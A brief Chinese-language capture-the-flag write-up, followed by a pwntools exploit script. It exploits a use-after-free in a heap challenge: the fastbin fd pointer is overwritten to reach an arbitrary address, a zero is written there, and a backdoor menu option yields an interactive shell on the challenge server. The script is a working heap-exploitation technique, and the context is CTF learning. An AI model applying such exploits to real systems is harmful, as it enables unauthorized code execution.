


# 这道题就是利用fastbin double free实现任意地址写

先找到目标修改地址的size大小，然后作为一个堆的申请地，由于存在UAF，所以可以修改被释放chunk的fd指针，然后再申请两次，就可以得到chunk3，进而修改目标地址了



# exp

```python
from pwn import *

context.log_level='debug'
p=remote("cbbec6ee6a113c90d6c027c8.tcp-ctf2.dasctf.com", 9999, ssl=True)

def allocate(size):
    p.recvuntil(b'choice>')
    p.sendline(b'1')
    p.recvuntil(b'size>')
    p.sendline(str(size).encode())

def remove(index):
    p.recvuntil(b'choice>')
    p.sendline(b'2')
    p.recvuntil(b'index>')
    p.sendline(str(index).encode())

def fill(index, content):
    p.recvuntil(b'choice>')
    p.sendline(b'3')
    p.recvuntil(b'index>')
    p.sendline(str(index).encode())
    p.sendline(content)

def backdoor():
    p.recvuntil(b'choice>')
    p.sendline(b'4')

allocate(0x40)
allocate(0x40)

remove(0)

fill(0,p64(0x602090-0x10))
allocate(0x40)
allocate(0x40)
fill(3, p64(0))

backdoor()

p.interactive()

```